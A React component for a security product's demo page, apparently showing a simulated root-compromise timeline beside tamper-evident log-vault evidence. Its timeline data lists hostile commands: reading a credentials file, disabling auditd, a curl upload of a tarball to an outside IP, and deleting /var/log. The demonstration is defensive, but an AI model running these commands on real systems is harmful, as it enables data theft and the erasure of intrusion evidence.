import React from 'react'
import { CodeTerminal } from './ui/CodeTerminal'
import { SectionHeader } from './ui/SectionHeader'
import { StatusBadge } from './ui/StatusBadge'
import { CheckStampGlyph, CrossRejectGlyph } from './ui/TechnicalIcons'

const TIMELINE_ROWS = [
  {
    ts: '14:01:12Z',
    hostCmd: 'cat /opt/hsp-decoy/.aws_prod_credentials',
    hostState: 'Log deleted locally at 14:01:26Z',
    vaultTech: 'T1552.001 · Canary Tripwire',
    vaultProof: 'Merkle leaf #04 (0x00 || sha256) sealed at receipt 14:01:12.041Z'
  },
  {
    ts: '14:01:18Z',
    hostCmd: 'auditctl -D && auditctl -e 0',
    hostState: 'Rejected by kernel (-EPERM: auditd -e 2 lock)',
    vaultTech: 'T1562.001 · Impair Defenses',
    vaultProof: 'EXECVE argv=["auditctl","-D"] signed by TPM2 ECDSA P-256'
  },
  {
    ts: '14:01:22Z',
    hostCmd: 'curl -k -T stage.tar https://198.51.100.77/drop',
    hostState: 'Bash history cleared (HISTFILE=/dev/null)',
    vaultTech: 'T1041 · Zeek OOB Flow Ledger',
    vaultProof: '1,048,576 B egress from hsp-gw · 0 B & 0 sessions to hsp-db:5432'
  },
  {
    ts: '14:01:26Z',
    hostCmd: 'systemctl kill -s SIGKILL rsyslogd && rm -rf /var/log/*',
    hostState: '/var/log empty (0 files remaining on host)',
    vaultTech: 'T1070.002 + Silence Pinpoint',
    vaultProof: 'Hex PROCTITLE decoded + signed heartbeat gap flagged at 14:01:27Z'
  }
] as const

const DRILL_CMD = `# Run ZeroBlind Purple-Team Breach Drill & Verify RFC 6962 Merkle Proofs
python3 scripts/hsp-breach-drill.py --output-dir /tmp/zeroblind-drill --incident-id DRILL-2026-001

# Export Live ZeroBlind Vault Evidence Pack (2-of-N Hardware Key Quorum via ssh-keygen -Y)
sudo hsp-incident freeze --incident-id INC-2026-001 \\
  --custodian-a alice --custodian-b bob --sig-a alice.sig --sig-b bob.sig`

export function FlightRecorderPanel(): React.JSX.Element {
  return (
    <div>
      <SectionHeader
        index="0.2"
        category="ZEROBLIND FLIGHT RECORDER (10.20.0.18:6514)"
        thesisPrimary="Root compromise wipes the host."
        thesisSecondary="The off-host ZeroBlind Merkle ledger keeps the timeline intact."
        exposition={
          <>
            &ldquo;We never promise you won&rsquo;t be breached; we guarantee you won&rsquo;t be blind.&rdquo;{' '}
            ZeroBlind&rsquo;s dedicated <code className="font-mono-tech text-xs text-[#181614]" translate="no">hsp-vault</code>{' '}
            accepts one-way <code className="font-mono-tech text-xs text-[#181614]" translate="no">x509/name</code> mutual-TLS
            ingestion with <code className="font-mono-tech text-xs text-[#181614]" translate="no">sshd</code> masked, sealing
            60&nbsp;s hash-chained batches and passive Zeek egress byte counts for cyber-insurance loss quantification.
          </>
        }
      />

      <div className="hsp-panel mt-8 grid grid-cols-1 divide-y divide-[#DDD5C7] md:grid-cols-3 md:divide-x md:divide-y-0">
        <div className="p-5">
          <div className="font-mono-tech text-[11px] font-medium text-[#696158]">01 // RFC 6962 MERKLE TREE</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#181614]">Domain-separated inclusion proofs</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#3D3833]">
            60&nbsp;s log slices hash-chained and signed via OpenSSL&nbsp;3 <code className="font-mono-tech" translate="no">tpm2</code>{' '}
            ECDSA P-256 keys with RFC&nbsp;3161 timestamp anchors.
          </p>
        </div>
        <div className="p-5">
          <div className="font-mono-tech text-[11px] font-medium text-[#696158]">02 // OUT-OF-BAND ZEEK SENSOR</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#181614]">Conditional negative DB proof</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#3D3833]">
            Passive IP-less SPAN interface (<code className="font-mono-tech" translate="no">hsp-tap</code>) measures exact outbound bytes and
            verifies <code className="font-mono-tech" translate="no">0&nbsp;B</code> reached <code className="font-mono-tech" translate="no">hsp-db:5432</code>.
          </p>
        </div>
        <div className="p-5">
          <div className="font-mono-tech text-[11px] font-medium text-[#696158]">03 // 2-OF-N HARDWARE QUORUM</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#181614]">Dual custodian freeze gate</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#3D3833]">
            Exporting a ZeroBlind Evidence Pack requires two distinct <code className="font-mono-tech" translate="no">ssh-keygen -Y verify</code>{' '}
            signatures against <code className="font-mono-tech" translate="no">allowed_custodians</code>.
          </p>
        </div>
      </div>

      <div className="hsp-panel mt-6 overflow-hidden">
        <div className="grid grid-cols-1 border-b border-[#DDD5C7] bg-[#ECE5D8] text-xs font-semibold lg:grid-cols-12">
          <div className="border-b border-[#DDD5C7] px-5 py-3 text-[#B33229] lg:col-span-5 lg:border-r lg:border-b-0">
            Compromised Guest View (<span className="font-mono-tech" translate="no">hsp-gw /var/log</span> after root wipe)
          </div>
          <div className="px-5 py-3 text-[#236B48] lg:col-span-7">
            ZeroBlind Sealed Vault Proof (<span className="font-mono-tech" translate="no">hsp-vault /var/lib/hsp-vault/chain</span>)
          </div>
        </div>

        <div className="divide-y divide-[#DDD5C7]">
          {TIMELINE_ROWS.map((row) => (
            <div key={row.ts} className="grid grid-cols-1 text-xs lg:grid-cols-12">
              <div className="flex flex-col justify-between gap-1.5 border-b border-[#DDD5C7]/60 bg-[#FAF8F4] px-5 py-3.5 lg:col-span-5 lg:border-r lg:border-b-0">
                <div className="flex items-center gap-2">
                  <span className="font-mono-tech text-[11px] text-[#696158] tabular-nums" translate="no">
                    {row.ts}
                  </span>
                  <code className="font-mono-tech truncate font-medium text-[#181614]" translate="no">
                    {row.hostCmd}
                  </code>
                </div>
                <div className="flex items-center gap-1.5 text-[#3D3833]">
                  <CrossRejectGlyph className="h-3.5 w-3.5 shrink-0 text-[#B33229]" />
                  <span>{row.hostState}</span>
                </div>
              </div>

              <div className="flex flex-col justify-between gap-1.5 bg-[#FFFFFF] px-5 py-3.5 lg:col-span-7">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <StatusBadge variant="ok" label={row.vaultTech} />
                  <span className="font-mono-tech text-[11px] text-[#696158] tabular-nums" translate="no">
                    Receipt {row.ts}
                  </span>
                </div>
                <div className="flex items-center gap-1.5 text-[#181614]">
                  <CheckStampGlyph className="h-3.5 w-3.5 shrink-0 text-[#236B48]" />
                  <span>{row.vaultProof}</span>
                </div>
              </div>
            </div>
          ))}
        </div>
      </div>

      <div className="mt-6">
        <CodeTerminal
          title="ZeroBlind Breach Drill & Quorum Freeze CLI"
          code={DRILL_CMD}
          ariaLabel="Copy ZeroBlind breach drill and quorum freeze commands"
        />
      </div>
    </div>
  )
}
